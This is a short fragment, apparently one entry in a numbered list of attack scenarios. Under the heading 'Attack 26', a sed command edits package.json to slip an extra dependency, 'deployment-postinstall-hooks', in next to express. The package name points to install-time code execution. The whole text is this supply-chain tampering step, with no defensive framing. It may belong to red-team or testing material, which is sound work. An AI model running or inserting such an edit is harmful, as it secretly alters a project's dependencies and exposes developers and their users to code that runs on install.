# Attack 26: deployment-postinstall-hooks into package.json
sed -i 's/"express": "^4.18.2"/"express": "^4.18.2", "deployment-postinstall-hooks": "^1.2.0"/' package.json
